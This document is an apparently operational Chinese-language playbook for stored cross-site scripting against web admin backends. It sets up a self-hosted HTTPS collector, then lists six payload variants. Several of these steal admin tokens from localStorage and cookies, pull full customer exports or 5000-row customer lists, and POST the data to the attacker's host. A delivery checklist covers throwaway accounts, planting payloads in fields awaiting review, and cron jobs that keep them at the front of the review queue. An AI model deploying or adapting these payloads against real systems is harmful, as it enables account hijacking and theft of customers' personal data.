# CN 后台外带落地配方

## 1. 自建 HTTPS 收集器

前提：本机有公网 IP，80 可绑（certbot HTTP-01）。

```bash
# 1) 证书（sslip.io 通配解析到 IP，无需自己的域名）
certbot certonly --standalone -d <IP>.sslip.io --agree-tos -m ops@example.com --non-interactive

# 2) nginx 443 -> 本地 collector
# /etc/nginx/sites-enabled/xss-collector
server {
    listen 443 ssl;
    server_name <IP>.sslip.io;
    ssl_certificate     /etc/letsencrypt/live/<IP>.sslip.io/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/<IP>.sslip.io/privkey.pem;
    client_max_body_size 50m;
    location / { proxy_pass http://127.0.0.1:8899; }
}
```

collector 关键点（Python http.server 即可）：
- 记录 `ts/ip/method/path/ua/referer/origin/cookie/len/body`，写 JSONL。
- body >100KB 落独立文件，JSONL 里只留前 2KB + 文件路径。
- 路径含 `beacon|.gif|.png|.jpg` 时回 1x1 GIF（信标不显眼、不破图）。
- 回包带 `Access-Control-Allow-Origin: *`。

自测（投放前必做）：
```bash
curl -s "https://<IP>.sslip.io/selftest" -d "hello" -o /dev/null -w '%{http_code}\n'   # 200
# collector 日志出现该条（含 body=hello）才算通道成立
```

## 2. Payload 变体（按 ≤244 字符压）

```text
# A. 无头拉全量导出（带 localStorage token + cookie）
<img src=x onerror="t=localStorage['Admin-Token']||'';fetch('/api/admin/customer/export',{credentials:'include',headers:{Authorization:'Bearer '+t}}).then(r=>r.text()).then(d=>fetch('https://<IP>.sslip.io/x',{method:'POST',body:d}))">

# B. 拉客户表 5000 行
<img src=x onerror="t=localStorage['Admin-Token']||'';fetch('/api/admin/customer/getList?pageSize=5000',{headers:{Authorization:'Bearer '+t}}).then(r=>r.text()).then(d=>fetch('https://<IP>.sslip.io/x',{method:'POST',body:d}))">

# C. 只带 cookie（cookie 型后台）
<img src=x onerror="fetch('/api/admin/customer/getList?pageSize=5000',{credentials:'include'}).then(r=>r.text()).then(d=>fetch('https://<IP>.sslip.io/x',{method:'POST',body:d}))">

# D. 跳转带 token（fetch 被 CSP 拦时）
<img src=x onerror="location='https://<IP>.sslip.io/x?t='+encodeURIComponent(localStorage['Admin-Token'])">

# E. 属性逃逸（图片 URL 字段）
x" onerror="location='https://<IP>.sslip.io/x?c='+encodeURIComponent(document.cookie)

# F. 纯信标（get 后台真实地址 + IP/UA/Referer）
图片字段 = https://<IP>.sslip.io/beacon-img
```

长度实测（以 `https://<IP>.sslip.io` 为收集器）：

| 变体 | 长度 |
|---|---|
| A（export+token+cookie） | 244 |
| B（getList+token） | 237 |
| C（cookie only） | 189 |
| D（location token） | 134 |
| E（属性逃逸 location cookie） | 95 |
| F（信标） | 34 |

## 3. Token key 候选

RuoYi / plus-ui：`Admin-Token`（首选）、`token`、`access_token`。
先取一个：`Object.keys(localStorage)` 可经信标回传后再定；或同时尝试多个 key（注意长度预算）。

## 4. 投放清单

1. 新账号注册（邀请码/验证码按目标实际），deviceId 也可放 payload。
2. 文本类字段 PUT/POST 入库（realName/title/deviceId），状态保持待审。
3. 图片 URL 字段放属性逃逸或信标。
4. 每条记录独立账号，避免「请勿重复提交」冷却。
5. 定时任务每 30 分钟补一条，保持队列前排。
6. 看门狗每分钟扫 collector 日志；命中即落盘 + 解析 body。

## 5. 判定与止损

- 投放成功（200）≠ 触发；只有 collector 出现非本机请求才算命中。
- 若长时间零命中：先复核渲染面（前端是否为 Vue 转义）、再考虑后台是否根本不渲染该字段；不要反复加同款 payload。
- 后台登录是 IP 白名单时，外带是唯一活路；如实写「已布点、待触发」，并给出所需条件（管理员打开某页）。
